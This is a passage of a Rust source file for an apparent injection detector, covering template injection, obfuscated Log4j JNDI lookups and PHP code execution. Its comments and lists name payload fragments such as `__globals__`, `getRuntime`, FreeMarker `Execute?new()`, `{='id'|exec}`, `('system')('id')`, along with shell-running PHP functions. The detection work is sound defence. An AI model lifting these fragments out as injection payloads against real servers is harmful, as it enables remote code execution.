    }
    None
}

/// What comes behind blanks and comments.
fn after_blanks(mut s: &[u8]) -> &[u8] {
    loop {
        s = s.trim_ascii_start();
        match s.strip_prefix(b"/*").and_then(|comment| effort::find(comment, b"*/").map(|end| &comment[end + 2..])) {
            Some(rest) => s = rest,
            None => return s,
        }
    }
}

/// Whether behind `document.` stands something that every page has, or something gets a value.
fn is_of_document(s: &[u8]) -> bool {
    let s = after_blanks(s);
    let end = s.iter().position(|b| !b.is_ascii_alphanumeric() && !matches!(b, b'_' | b'$')).unwrap_or(s.len());
    let (name, rest) = (&s[..end], after_blanks(&s[end..]));
    let begins = |with: &[u8]| name.get(..with.len()).is_some_and(|start| start.eq_ignore_ascii_case(with));
    name.is_empty()
        || rest.starts_with(b"\\")
        || rest.starts_with(b"=") && !rest.starts_with(b"==")
        || OF_DOCUMENT.has(name)
        || [&b"get"[..], b"query", b"create", b"on"].iter().any(|with| begins(with))
}

// Templates

/// The brackets in which templates have code, and how they close.
const BRACKETS: [(&[u8], &[u8]); 16] = [
    (b"{{", b"}}"),
    (b"{!!", b"!!}"),
    (b"{%", b"%}"),
    (b"${", b"}"),
    (b"#{", b"}"),
    (b"*{", b"}"),
    (b"@{", b"}"),
    (b"~{", b"}"),
    (b"%{", b"}"),
    (b"<%=", b"%>"),
    (b"<%", b"%>"),
    (b"[[", b"]]"),
    (b"[#", b"]"),
    (b"[=", b"]"),
    (b"[%", b"%]"),
    (b"<#", b">"),
];

/// What the libraries of Java ask for a value in ${env:NAME}.
static ASKED: Words = Words::new(&[
    "base64",
    "base64Decoder",
    "base64Encoder",
    "bundle",
    "const",
    "ctx",
    "date",
    "dns",
    "docker",
    "env",
    "event",
    "file",
    "java",
    "jndi",
    "k8s",
    "localhost",
    "log4j",
    "lower",
    "main",
    "map",
    "marker",
    "properties",
    "resourceBundle",
    "script",
    "sd",
    "spring",
    "sys",
    "upper",
    "url",
    "urlDecoder",
    "urlEncoder",
    "web",
    "xml",
    "xmlDecoder",
]);

/// Whether a library for logs in Java would fetch something from an address: `${${a:-j}ndi:…}`. It works out what is inside first, and `${name:-x}`
/// is x where the name has no value.
fn asks_for_address(s: &[u8]) -> bool {
    /// Nobody needs more of them, one inside the other.
    const MOST: usize = 16;
    let mut plain: Vec<u8> = Vec::with_capacity(s.len());
    // Where the text of each one begins, and where the value behind its name does.
    let mut open: Vec<(usize, Option<usize>)> = Vec::new();
    let mut at = 0;
    while let Some(c) = s.get(at) {
        at += 1;
        if *c == b'$' && s.get(at) == Some(&b'{') {
            if open.len() == MOST {
                return true;
            }
            open.push((plain.len(), None));
            at += 1;
            continue;
        }
        if *c == b'}'
            && let Some((from, value)) = open.pop()
        {
            let inside = &plain[from..];
            if inside.len() > 5 && inside[..5].eq_ignore_ascii_case(b"jndi:") {
                return true;
            }
            let name = inside.iter().position(|c| *c == b':').unwrap_or(0);
            let skip = value.map(|value| value - from).or_else(|| among(&inside[..name], &["lower", "upper", "date"]).then_some(name + 1));
            // A name without a value is nothing.
            plain.drain(from..skip.map_or(plain.len(), |skip| from + skip));
            continue;
        }
        plain.push(*c);
        if let Some((from, value @ None)) = open.last_mut()
            && plain.len() >= *from + 2
            && plain.ends_with(b":-")
        {
            *value = Some(plain.len());
        }
    }
    false
}

/// Whether a template would work something out. `${name}` and `{{ user.name }}` only stand for a value.
pub fn in_template(s: &[u8]) -> bool {
    // ${::-j} has nothing but the value for the case that there is none, which hides a word.
    if memmem::find(s, b"${").is_some() && (asks_for_address(s) || memmem::find(s, b"${::-").is_some()) {
        return true;
    }
    // $\A{1+1}, which a filter for messages takes for ${1+1}
    if places(s, b"$\\").any(|at| {
        let name = &s[at + 2..];
        let name = name.strip_prefix(b"\\").unwrap_or(name);
        matches!(name, [letter, b'{', ..] if letter.is_ascii_alphabetic())
    }) {
        return true;
    }
    if is_of_template(s) {
        return true;
    }
    // <%@ page import="java.io.*" %>
    let is_directive = |s: &[u8]| {
        among(
            &s[..s.iter().position(|c| !c.is_ascii_alphabetic()).unwrap_or(s.len())],
            &[
                "page",
                "include",
                "taglib",
                "import",
                "tag",
                "webhandler",
                "webservice",
                "control",
                "master",
                "assembly",
                "register",
                "language",
            ],
        )
    };
    if places(s, b"<%@").any(|at| is_directive(s[at + 3..].trim_ascii_start())) {
        return true;
    }
    for at in effort::tries(memchr::memchr_iter(b'{', s).chain(memchr::memchr_iter(b'<', s)).chain(memchr::memchr_iter(b'[', s))) {
        // {!1+2} is a whole text. In a script !a() stands behind a bracket too.
        let is_not = s[at..].starts_with(b"{!") && at == 0;
        let from = if at > 0 && s[at] == b'{' && b"$#*@~%".contains(&s[at - 1]) && s.get(at + 1) != Some(&b'{') { at - 1 } else { at };
        let known = BRACKETS.iter().find(|(open, _)| s[from..].starts_with(open)).copied().or(is_not.then_some((b"{!", b"}")));
        let Some((open, close)) = known else { continue };
        let inside = &s[from + open.len()..];
        // {{=, {{- and {{: of some languages
        let inside = &inside[inside.iter().take_while(|c| b"=-#!~&@:".contains(c)).count()..];
        // Whatever stands around these words: nobody writes them into a text.
        if let Some(end) = effort::find(inside, close)
            && [&b"constructor"[..], b"__class__", b"__globals__", b"__init__", b"getRuntime", b"T(java", b"__import__"]
                .iter()
                .any(|word| effort::find(&inside[..end], word).is_some())
        {
            return true;
        }
        // FreeMarker: ${a?api}, ${"freemarker.template.utility.Execute"?new()}
        if matches!(open, b"${" | b"<#")
            && let Some(end) = effort::find(inside, close)
            && places(&inside[..end], b"?").any(|at| {
                let word = &inside[at + 1..end];
                let length = word.iter().take_while(|c| is_name(**c)).count();
                among(&word[..length], &["api", "new", "eval", "interpret"])
                    && !matches!(after_blanks(&word[length..]).first(), Some(b':' | b'?'))
            })
        {
            return true;
        }
        // ${env:NAME} asks something else for the value.
        let word = inside.iter().take_while(|c| c.is_ascii_alphanumeric()).count();
        if open == b"${" && inside.get(word) == Some(&b':') && ASKED.has(&inside[..word]) {
            return true;
        }
        if let Some((acts, length)) = read(inside, Kind::Template, false, Some(close)) {
            let text = inside[..length - close.len()].trim_ascii();
            if open == b"[[" && (asks_documents(text) || is_selector(text)) {
                continue;
            }
            // What only few languages have around their code has to look like code.
            let is_code = matches!(open, b"{{" | b"{%" | b"${" | b"<%" | b"<%=" | b"[[") || !text.iter().any(|c| b"`?!;~^\\".contains(c));
            let has_text = is_code && has_words(text);
            let is_sum = acts.computes && is_sum(without_start(text));
            if matches!(open, b"[=" | b"[%" | b"<#") && !is_sum {
                continue;
            }
            // ${UIPID()} and {{ a.b }} are places that a program fills. {{config}} shows what the program knows.
            let first = text.iter().take_while(|c| is_name(**c)).count();
            // {% config %} says what to do and not what to show.
            let shows = open != b"{%"
                && among(&text[..first], &["config", "settings", "self", "_self", "env", "process", "global", "globals", "application"])
                || OF_SERVER.has(&text[..first])
                || matches!(open, b"{{" | b"{%") && gives_settings(text);
            // ${request} and <%= param.x %>, while {{ request.id }} is a field of somebody's own.
            let shows = shows
                || among(&text[..first], &["request", "response"]) && first == text.len()
                || among(&text[..first], &["request", "response", "param", "header", "cookie", "session"])
                    && (first == text.len() && open == b"${" || !matches!(open, b"{{" | b"{%" | b"${"));
            // {{ price | currency }}
            let is_binding = open == b"{{" && !acts.calls && is_binding(text);
            let runs = open == b"${" && acts.calls && (PHP_CALLS.has(&text[..first]) || among(&text[..first], &["sleep", "usleep"]));
            if !is_binding && (runs || acts.calls && (acts.reaches || has_text) || acts.computes && has_text || is_sum || shows) {
                return true;
            }
        }
    }
    false
}

/// Whether there is nothing but numbers and what one does with them: `7*7`, `(1+2)/3 == 1`
fn is_sum(text: &[u8]) -> bool {
    text.iter().all(|c| c.is_ascii_digit() || b" +-*/%^().=<>!".contains(c))
        && text.first().is_some_and(|c| c.is_ascii_digit() || *c == b'(')
        && text.windows(2).any(|two| b"+-*/%^".contains(&two[0]) || b"+-*/%^".contains(&two[1]))
}

/// What a language wants to be worked out, without the word in front of it: `7*7` of `if 7*7`, `set x = 7*7` and `assign x=7*7`
fn without_start(text: &[u8]) -> &[u8] {
    let length = |s: &[u8]| s.iter().take_while(|c| is_name(**c)).count();
    let word = length(text);
    if among(&text[..word], &["if", "elif", "elseif", "print"]) {
        return after_blanks(&text[word..]);
    }
    if among(&text[..word], &["set", "assign", "global", "local", "var", "let"]) {
        let rest = after_blanks(&text[word..]);
        let value = after_blanks(&rest[length(rest)..]);
        if let Some(value) = value.strip_prefix(b"=") {
            return after_blanks(value);
        }
    }
    text
}

/// Whether there is code that only the templates of one language have: `#set($x = 7*7)`, `${.data_model}`, `{$smarty.version}`, `@(7*7)`,
/// `@php … @endphp`, `{{printf "%s" .}}`, `{% debug %}`.
fn is_of_template(s: &[u8]) -> bool {
    let length = |s: &[u8]| s.iter().take_while(|c| is_name(**c)).count();
    // The value that stands in a bracket which opens before it.
    let in_bracket = |rest: &[u8]| {
        let end = effort::find(&rest[..rest.len().min(256)], b")")?;
        Some(rest[..end].trim_ascii().to_vec())
    };
    // Velocity: #set($x = 7*7), #foreach($i in [1..3])
    places(s, b"#").any(|at| {
        let rest = &s[at + 1..];
        let word = length(&rest[..rest.len().min(16)]);
        among(&rest[..word], &["set", "foreach", "evaluate", "define"])
            && after_blanks(&rest[word..]).strip_prefix(b"(").map(after_blanks).and_then(|rest| rest.strip_prefix(b"$")).is_some_and(|rest| {
                let rest = after_blanks(&rest[length(rest)..]);
                rest.starts_with(b"in ") || rest.strip_prefix(b"=").and_then(in_bracket).is_some_and(|value| is_sum(&value))
            })
    })
        // ColdFusion: <cfset a = 1>
        || places(s, b"<cf").any(|at| {
            let rest = &s[at + 3..];
            among(
                &rest[..length(rest)],
                &["output", "set", "query", "execute", "include", "file", "dump", "script", "http", "object", "invoke", "module", "directory", "registry"],
            )
        })
        // A style for a document that asks more than the document: <xsl:value-of select="system-property('xsl:vendor')"/>
        || places(s, b"<xsl:").next().is_some()
            && [&b"system-property("[..], b"document(", b"unparsed-text(", b"php:function", b"xsl:include", b"xsl:import", b"msxsl:script"]
                .iter()
                .any(|word| places(s, word).next().is_some())
        // FreeMarker: ${.data_model}, <#list .globals?keys as k>
        || [&b"${."[..], b"[=.", b"<#list .", b"<#assign ."].iter().any(|start| {
            places(s, start).any(|at| {
                let rest = &s[at + start.len()..];
                among(&rest[..length(rest)], &["data_model", "globals", "main", "version", "vars", "namespace", "locals", "current_template_name"])
            })
        })
        // Smarty and Latte: {$smarty.version}, {math equation="…"}, {=7*7}, {$x=7*7}
        || places(s, b"{").any(|at| {
            let rest = &s[at + 1..];
            let value = rest.strip_prefix(b"$").map_or(rest, |rest| &rest[length(rest)..]);
            rest.strip_prefix(b"$smarty.").is_some_and(|rest| {
                among(&rest[..length(rest)], &["version", "template", "template_object", "current_dir", "server", "env", "const"])
            }) || rest.starts_with(b"math equation=")
                || (at == 0 || !b"$#*@~%{".contains(&s[at - 1]))
                    && effort::find(&value[..value.len().min(64)], b"}").is_some_and(|end| {
                        value[..end].strip_prefix(b"=").is_some_and(|text| {
                            // {='id'|exec}
                            let filter = memchr::memrchr(b'|', text).map(|at| text[at + 1..].trim_ascii());
                            is_sum(text.trim_ascii()) || filter.is_some_and(|name| PHP_CALLS.has(name))
                        })
                            // {7*7} alone
                            || at == 0 && end + 2 == s.len() && value.len() == rest.len() && is_sum(&value[..end]) && value[..end].contains(&b'*')
                    })
        })
        // Razor: @(7*7), @DateTime.Now, and @php … @endphp of Blade
        || places(s, b"@").any(|at| {
            let rest = &s[at + 1..];
            let is_start = at == 0 || !is_name(s[at - 1]) && s[at - 1] != b'.';
            let word = length(&rest[..rest.len().min(16)]);
            is_start
                && (rest.strip_prefix(b"(").and_then(in_bracket).is_some_and(|value| is_sum(&value))
                    || ["DateTime", "Environment", "AppDomain", "Assembly"].iter().any(|name| rest[..word] == *name.as_bytes())
                        && matches!(rest[word..], [b'.', letter, ..] if letter.is_ascii_uppercase())
                    || rest.starts_with(b"php") && word == 3 && effort::find(rest, b"@endphp").is_some())
        })
        // Go: {{printf "%s" .}}, {{.System "id"}}, and what shows all that Django and Tornado know
        || [&b"{{"[..], b"{%"].iter().any(|open| {
            places(s, open).any(|at| {
                let rest = after_blanks(s[at + 2..].strip_prefix(b"-").unwrap_or(&s[at + 2..]));
                let is_method = rest.starts_with(b".") && rest.get(1).is_some_and(u8::is_ascii_uppercase);
                let word = if is_method { 1 + length(&rest[1..]) } else { length(rest) };
                let behind = &rest[word..];
                let value = after_blanks(behind);
                let has_value = behind.len() > value.len() && matches!(value, [b'"' | b'`', ..]);
                if *open == b"{%" {
                    let word = &rest[..word];
                    word == b"debug" && value.starts_with(b"%}")
                        || word == b"get_admin_log"
                        || word == b"include" && (value.starts_with(b"request.") || value.starts_with(b"url"))
                        || word == b"raw" && value.starts_with(b"handler.")
                } else {
                    has_value && (is_method || among(&rest[..word], &["printf", "print", "println", "html", "js", "urlquery", "call"]))
                        || rest.starts_with(b"handler.settings")
                        || rest.starts_with(b"handler.application")
                        || rest.starts_with(b"messages.storages.")
                        // All that the page has been given
                        || s.len() < 12 && at == 0 && rest.starts_with(b".") && after_blanks(&rest[1..]) == b"}}"
                }
            })
        })
}

/// Whether the text chooses elements of a page by an attribute, as in a name that Tailwind makes: `.\[\&\[src\^\=\'data\:image\/bmp\'\]\]`
fn is_selector(text: &[u8]) -> bool {
    let name = text.iter().take_while(|c| c.is_ascii_alphanumeric() || matches!(c, b'-' | b'_')).count();
    let (attribute, rest) = text.split_at(name);
    let rest = rest.first().filter(|c| b"^$*~|".contains(c)).map_or(rest, |_| &rest[1..]);
    let Some([quote @ (b'\'' | b'"'), inside @ ..]) = rest.strip_prefix(b"=") else { return false };
    !attribute.is_empty() && memchr(*quote, inside) == Some(inside.len() - 1)
}

/// Whether these are the questions that an application asks a store of documents, one behind the other: `at(document.type, "blog")`. What stands in
/// their brackets are fields, words and numbers, and nothing that runs: `:d = at(my.page.uid, "a")][date.after(document.first_publication_date, 1)`
fn asks_documents(text: &[u8]) -> bool {
    const ASKED: [&str; 18] = [
        "at",
        "not",
        "any",
        "in",
        "fulltext",
        "has",
        "missing",
        "similar",
        "date.after",
        "date.before",
        "date.between",
        "date.day-of-month",
        "date.month",
        "date.year",
        "geopoint.near",
        "number.gt",
        "number.lt",
        "number.inRange",
    ];
    let is_question = |part: &[u8]| {
        let part = part.trim_ascii();
        let part = part.strip_prefix(b":d").map_or(part, |rest| rest.trim_ascii_start().strip_prefix(b"=").unwrap_or(rest)).trim_ascii();
        let Some(open) = part.iter().position(|c| *c == b'(') else { return false };
        let Some(inside) = part[open + 1..].strip_suffix(b")") else { return false };
        ASKED.iter().any(|name| part[..open] == *name.as_bytes())
            && (inside.starts_with(b"document") || inside.starts_with(b"my."))
            && !inside.iter().any(|c| matches!(c, b'(' | b')' | b'{' | b'}' | b'`' | b'$' | b'<' | b';' | b'='))
    };
    // ["a", "b"] is a list, and ][ stands between two questions.
    let mut rest = text;
    while let Some(at) = memmem::find(rest, b")][") {
        if !is_question(&rest[..at + 1]) {
            return false;
        }
        rest = &rest[at + 3..];
    }
    is_question(rest)
}

/// Whether the settings of the program are the value of something: `{% set a=config %}`, `{{ "x" and config }}`. A part of them, as in config.title,
/// is for everybody, and `{% if config %}` shows nothing.
fn gives_settings(text: &[u8]) -> bool {
    let first = text.iter().take_while(|c| is_name(**c)).count();
    if among(&text[..first], &["if", "elif", "elseif", "unless"]) {
        return false;
    }
    let (mut at, mut quote) = (first, None);
    while let Some(&c) = text.get(at) {
        let length = text[at..].iter().take_while(|c| is_name(**c)).count();
        match quote {
            Some(open) if c == open => quote = None,
            Some(_) => {}
            None if matches!(c, b'\'' | b'"') => quote = Some(c),
            None if length > 0 => {
                let is_part = text[..at].trim_ascii_end().ends_with(b".");
                let rest = after_blanks(&text[at + length..]);
                let is_other = matches!(rest.first(), Some(b'.' | b':')) || rest.starts_with(b"=") && !rest.starts_with(b"==");
                if !is_part && !is_other && among(&text[at..at + length], &["config", "self", "_self", "globals"]) {
                    return true;
                }
            }
            None => {}
        }
        at += length.max(1);
    }
    false
}

// PHP

/// Functions that run something, read or write files, or show what the server is.
static PHP_CALLS: Words = Words::new(&[
    "dl",
    "system",
    "exec",
    "shell_exec",
    "passthru",
    "popen",
    "proc_open",
    "pcntl_exec",
    "eval",
    "assert",
    "create_function",
    "call_user_func",
    "call_user_func_array",
    "preg_replace",
    "phpinfo",
    "phpversion",
    "phpcredits",
    "file_get_contents",
    "file_put_contents",
    "readfile",
    "fopen",
    "file",
    "fpassthru",
    "highlight_file",
    "show_source",
    "php_strip_whitespace",
    "parse_ini_file",
    "include",
    "include_once",
    "require",
    "require_once",
    "base64_decode",
    "gzinflate",
    "gzuncompress",
    "str_rot13",
    "convert_uudecode",
    "array_map",
    "array_filter",
    "usort",
    "uasort",
    "uksort",
    "array_walk",
    "ob_start",
    "register_shutdown_function",
    "unserialize",
    "ini_set",
    "putenv",
    "getenv",
    "mail",
    "move_uploaded_file",
    "copy",
    "unlink",
    "chmod",
    "scandir",
    "glob",
    "opendir",
    "dir",
    "fsockopen",
    "curl_exec",
    "get_defined_vars",
    "posix_getpwuid",
    "print_r",
    "var_dump",
]);

static PHP_VARIABLES: Words = Words::new(&[
    "$_GET",
    "$_POST",
    "$_REQUEST",
    "$_COOKIE",
    "$_SERVER",
    "$_FILES",
    "$_ENV",
    "$_SESSION",
    "$GLOBALS",
    "$HTTP_RAW_POST_DATA",
    "$argv",
]);

/// Settings with which PHP runs or reads something else.
const PHP_SETTINGS: [&str; 26] = [
    "allow_url_include",
    "allow_url_fopen",
    "auto_prepend_file",
    "auto_append_file",
    "disable_functions",
    "disable_classes",
    "open_basedir",
    "extension",
    "extension_dir",
    "zend_extension",
    "error_log",
    "session.save_path",
    "session.save_handler",
    "session.auto_start",
    "sendmail_path",
    "mail.log",
    "include_path",
    "safe_mode",
    "suhosin.simulation",
    "cgi.force_redirect",
    "cgi.redirect_status_env",
    "unserialize_callback_func",
    "opcache.preload",
    "ffi.enable",
    "default_charset",
    "enable_dl",
];

/// Whether quotes stand around something that has a letter or a digit in it.
fn has_words(code: &[u8]) -> bool {
    let mut rest = code;
    while let Some(at) = rest.iter().position(|c| matches!(c, b'\'' | b'"')) {
        let inside = &rest[at + 1..];
        let Some(end) = memchr(rest[at], inside) else { return false };
        if inside[..end].iter().any(|c| c.is_ascii_alphanumeric() || *c >= 0x80) {
            return true;
        }
        rest = &inside[end + 1..];
    }
    false
}

/// What a page of Java knows about its server.
static OF_SERVER: Words = Words::new(&[
    "applicationscope",
    "sessionscope",
    "requestscope",
    "pagescope",
    "pagecontext",
    "paramvalues",
    "headervalues",
    "initparam",
    "facescontext",
    "$smarty",
]);

/// Whether a template only shows a value in another form: `{{ order.date | date:'short' }}`
fn is_binding(text: &[u8]) -> bool {
    /// What the programs of pages offer for that. None of them takes the name of a function.
    static FORMS: Words = Words::new(&[
        "abs",
        "async",
        "capitalize",
        "capitalizefirst",
        "currency",
        "date",
        "default",
        "e",
        "escape",
        "first",
        "handle",
        "img_url",
        "i18n",
        "join",
        "json",
        "keyvalue",
        "length",
        "limitto",
        "linky",
        "lower",
        "lowercase",
        "money",
        "number",
        "orderby",
        "percent",
        "pluralize",
        "round",
        "slice",
        "t",
        "title",
        "titlecase",
        "translate",
        "trim",
        "truncate",
        "upper",
        "uppercase",
    ]);
    let mut parts = text.split(|c| *c == b'|');
    let name = parts.next().unwrap_or_default().trim_ascii();
    let is_field = name.first().is_some_and(|c| c.is_ascii_alphabetic() || *c == b'_')
        && name.iter().all(|c| is_name(*c) || matches!(c, b'.' | b'[' | b']'))
        && !name.starts_with(b"__")
        && memmem::find(name, b"__").is_none();
    let mut count = 0;
    is_field
        && parts.all(|part| {
            count += 1;
            let part = part.trim_ascii();
            let end = part.iter().position(|c| !is_name(*c)).unwrap_or(part.len());
            let rest = part[end..].trim_ascii();
            FORMS.has(&part[..end]) && (rest.is_empty() || rest[0] == b':' && !rest.iter().any(|c| matches!(c, b'(' | b'{' | b'[' | b'\\')))
        })
        && count > 0
}

/// `<?php` in base64, wherever it begins in a group of three signs: a picture that is a program, `data:image/png;base64,PD9waHAg…`
pub fn hides_php(s: &[u8]) -> bool {
    [&b"PD9waH"[..], b"w/cGhw", b"8P3Boc"].iter().any(|start| memmem::find(s, start).is_some())
}

/// Whether PHP would run something in `s`. What stands in the brackets of a template, `in_template` finds.
pub fn in_php(s: &[u8]) -> bool {
    in_tag(s) || calls_php(s, false) || sets_php(s) || runs_shell(s) || in_text(s) || ends_php(s)
}

/// Whether that is so without a doubt: what is called gets a text or a variable, and not the names of fields as in GraphQL.
pub fn surely_in_php(s: &[u8]) -> bool {
    in_tag(s) || calls_php(s, true) || sets_php(s) || in_text(s) || ends_php(s)
}

/// `exit(1);` where a statement begins, and `$GLOBALS['a']`
fn ends_php(s: &[u8]) -> bool {
    let is_statement = |at: usize| {
        let rest = s[at..].trim_ascii_start();
        let end = rest.iter().take(8).position(|c| !c.is_ascii_alphabetic()).unwrap_or(0);
        among(&rest[..end], &["exit", "die", "sleep", "usleep"])
            && rest[end..].starts_with(b"(")
            && memchr(b')', &rest[end..])
                .is_some_and(|close| matches!(rest[end + close + 1..].trim_ascii_start().first(), None | Some(b';' | b'/' | b'#')))
    };
    // ');echo 'a'.md5('b');//
    let goes_on = || {
        let Some(at) = s.iter().take(64).position(|c| matches!(c, b'\'' | b'"')) else { return false };
        let Some(rest) = s[at + 1..].trim_ascii_start().strip_prefix(b")") else { return false };
        let Some(rest) = rest.trim_ascii_start().strip_prefix(b";") else { return false };
        let code = rest.trim_ascii();
        code.strip_suffix(b"//").or_else(|| code.strip_suffix(b"#")).or_else(|| code.strip_suffix(b"/*")).is_some_and(|code| {
            code.trim_ascii_end().ends_with(b";") && code.iter().any(|c| matches!(c, b'(' | b'\'' | b'"' | b'`' | b'$'))
        })
    };
    // echo md5("a"); is a whole program, and no sentence.
    let writes = || {
        let Some(rest) = s.trim_ascii().strip_prefix(b"echo").or_else(|| s.trim_ascii().strip_prefix(b"print")) else { return false };
        let call = rest.trim_ascii_start();
        let name = call.iter().take_while(|c| is_name(**c)).count();
        call.len() < rest.len() && name > 1 && call[name..].starts_with(b"(") && call.ends_with(b");")
    };
    is_statement(0)
        || writes()
        || effort::tries(memchr::memchr_iter(b';', s)).any(|at| is_statement(at + 1))
        || goes_on()
        || places(s, b"$GLOBALS[").next().is_some()
}

/// A variable of the request within a text of PHP: {$_GET['a']}
fn in_text(s: &[u8]) -> bool {
    places(s, b"{$").any(|at| {
        let name = &s[at + 1..];
        let name = &name[..1 + name[1..].iter().take(32).take_while(|c| is_name(**c)).count()];
        PHP_VARIABLES.has(name) && s.get(at + 1 + name.len()) == Some(&b'[')
    })
}

/// PHP gives what stands between two backquotes to a shell, if the text around them is code: from its beginning, behind a quote that ends a
/// text of the program, or in the brackets of `${…}`.
fn runs_shell(s: &[u8]) -> bool {
    let Some(first) = memchr(b'`', s) else { return false };
    let does =
        |from: usize, is_value: bool, end: Option<&[u8]>| read(&s[from..], Kind::Php, is_value, end).is_some_and(|(acts, _)| acts.commands);
    does(0, false, None)
        || does(0, true, None)
        || b"'\"".iter().copied().any(|quote| memchr(quote, &s[..first]).is_some_and(|at| does(at + 1, true, None)))
        || places(s, b"${").any(|at| does(at + 2, false, Some(b"}")))
        // print(`id`) says it, whatever stands around it.
        || places(s, b"(`").any(|at| {
            let name = s[..at].iter().rev().take_while(|c| is_name(**c)).count();
            let inside = &s[at + 2..];
            name > 2 && memchr(b'`', inside).is_some_and(|end| super::shell::is_command_line(&inside[..end]))
        })
}

/// `$name;`, `$name=` and the like
fn names_variable(code: &[u8]) -> bool {
    effort::tries(memchr::memchr_iter(b'$', code)).any(|at| {
        let name = &code[at + 1..];
        let length = name.iter().position(|c| !is_name(*c)).unwrap_or(name.len());
        length > 0
            && !name[0].is_ascii_digit()
            && matches!(
                name[length..].trim_ascii_start(),
                [] | [b';' | b'=' | b'[' | b'(' | b'.' | b',' | b')', ..] | [b'-', b'>', ..] | [b'?', b'>', ..]
            )
    })
}

/// `<?php …`, `<?= …` and `<? …`
fn in_tag(s: &[u8]) -> bool {
    places(s, b"<?").any(|at| {
        let rest = &s[at + 2..];
        if rest.len() >= 3 && rest[..3].eq_ignore_ascii_case(b"php") {
            return rest.get(3).is_none_or(|c| !c.is_ascii_alphanumeric());
        }
        let (rest, is_result) = rest.strip_prefix(b"=").map_or((rest, false), |rest| (rest, true));
        if rest.len() >= 3 && rest[..3].eq_ignore_ascii_case(b"xml") || !is_result && !rest.first().is_some_and(u8::is_ascii_whitespace) {
            return false;
        }
        let code = &rest[..effort::find(rest, b"?>").unwrap_or(rest.len())];
        // PHP runs nothing of a file whose brackets do not close.
        read(code, Kind::Php, false, None).is_some_and(|(acts, _)| {
            !acts.is_open
                && (acts.commands
                    || acts.calls
                    || acts.computes
                    || is_result && code.len() > 4
                    || [&b"echo "[..], b"print "].iter().any(|word| code.trim_ascii_start().starts_with(word))
                    || !code.trim_ascii_start().starts_with(b"#") && names_variable(code))
        })
    }) || effort::tries(memchr::memchr2_iter(b'[', b'{', s)).any(|at| {
        // [php], [/php] and [\php], {php} and {/php}
        let rest = &s[at + 1..];
        let rest = rest.strip_prefix(b"/").or_else(|| rest.strip_prefix(b"\\").filter(|_| s[at] == b'[')).unwrap_or(rest);
        rest.len() > 3 && rest[..3].eq_ignore_ascii_case(b"php") && rest[3] == s[at] + 2
    })
}

/// name(…) with something in the brackets that PHP can work with.
fn calls_php(s: &[u8], is_strict: bool) -> bool {
    for at in effort::tries(memchr::memchr_iter(b'(', s)) {
        let before = s[..at].trim_ascii_end();
        let gap = at - before.len();
        let inside = &s[at + 1..];
        let start = before.iter().rposition(|c| !is_name(*c) && *c != b'\\').map_or(0, |n| n + 1);
        let (front, name) = before.split_at(start);
        let is_variable = is_variable(front, name);
        // "Use var_dump() to see it": without an argument only these do something.
        if is_empty(inside)
            && !is_variable
            && PHP_CALLS.has(name)
            && !among(name, &["phpinfo", "phpversion", "phpcredits", "getenv", "get_defined_vars"])
        {
            continue;
        }
        // $_GET['a']('b'), ('system')('id'), (system)('id') and "system"('id')
        let is_bare = || {
            front.strip_suffix(b")").is_some_and(|front| {
                front
                    .iter()
                    .rposition(|c| *c == b'(')
                    .is_some_and(|open| PHP_CALLS.has(front[open + 1..].trim_ascii()) && !front[..open].last().is_some_and(|c| is_name(*c)))
            })
        };
        let is_made =
            name.is_empty() && matches!(front.last(), Some(b')' | b']' | b'}' | b'\'' | b'"')) && (is_callable(front) || is_bare());
        if !(is_variable || is_made || PHP_CALLS.has(name.strip_prefix(b"\\").unwrap_or(name))) {
            continue;
        }
        let Some((acts, length)) = read(inside, Kind::Php, false, Some(b")")) else { continue };
        let inside = &inside[..length - 1];
        let is_word = !acts.calls && !inside.iter().any(|c| matches!(c, b'\'' | b'"' | b'$' | b'`') || gap == 0 && c.is_ascii_digit());
        // system(id) runs, "the operating system (OS)" does not.
        let is_word = is_word && (gap > 0 || super::names::of_unix(inside.trim_ascii()).is_none()) && !inside.trim_ascii().is_empty();
        // "Copy (2)" is a file, and "file(id,name,owners(email))" asks for fields: no program has bare words beside each other.
        let is_list =
            !(is_variable || is_made) && (is_count(name, inside) || gap == 0 && names_fields(inside) || names_module(name, inside));
        // regex.exec(text) is JavaScript.
        let is_method = front.ends_with(b".")
            && front.len() > 1
            && is_name(front[front.len() - 2])
            && !inside.iter().any(|c| matches!(c, b'\'' | b'"' | b'$'));
        let is_unclear = is_strict
            && !(name.eq_ignore_ascii_case(b"phpinfo")
                || inside.trim_ascii_start().first().is_some_and(|c| b"'\"$`".contains(c))
                || acts.calls);
        if !(is_word || is_list || is_method || is_unclear || gap > 0 && inside.trim_ascii().is_empty()) {
            return true;
        }
    }
    false
}

/// Whether the brackets that were opened in front of `inside` have nothing in them.
fn is_empty(inside: &[u8]) -> bool {
    inside.iter().find(|c| !c.is_ascii_whitespace()) == Some(&b')')
}

/// Of all the functions only phpinfo does something with a number alone.
fn is_count(name: &[u8], inside: &[u8]) -> bool {
    let inside = inside.trim_ascii();
    !inside.is_empty() && inside.iter().all(u8::is_ascii_digit) && !name.eq_ignore_ascii_case(b"phpinfo")
}

/// require('events') and require(['jquery'], function ($) { … }) belong to JavaScript. PHP needs a file, which has an ending.
fn names_module(name: &[u8], inside: &[u8]) -> bool {
    let inside = inside.trim_ascii();
    name == b"require"
        && (inside.starts_with(b"[")
            || inside.len() > 2
                && inside[1..inside.len() - 1].iter().all(|c| is_name(*c) || b"-./@".contains(c))
                && !inside.starts_with(b"$")
                && memmem::find(inside, b"..").is_none()
                && !inside.ends_with(b".php'")
                && !inside.ends_with(b".php\"")
                && inside[1] != b'/')
}

/// Whether a list holds two or more bare words, none of which is a function that runs or reads something.
fn names_fields(inside: &[u8]) -> bool {
    let is_word = |item: &&[u8]| {
        item.iter().all(|c| is_name(*c)) && item.first().is_some_and(u8::is_ascii_alphabetic) && item.iter().any(u8::is_ascii_lowercase)
    };
    let mut words = inside.split(|c| *c == b',').map(<[u8]>::trim_ascii).filter(is_word).peekable();
    words.peek().is_some() && words.clone().count() > 1 && !words.any(|word| PHP_CALLS.has(word))
}

/// Whether the text gives this variable a value before it.
fn is_given(before: &[u8], name: &[u8]) -> bool {
    let mut rest = before;
    for _ in 0..16 {
        let Some(at) = effort::find(rest, name) else { return false };
        rest = &rest[at + name.len()..];
        if rest.trim_ascii_start().starts_with(b"=") {
            return true;
        }
    }
    false
}

/// Whether what stands before a bracket can be the name of a function that PHP works out first: $_GET['a'], ('sys'.'tem'), ['system'][0]
fn is_callable(before: &[u8]) -> bool {
    let mut piece = &before[before.len().saturating_sub(512)..];
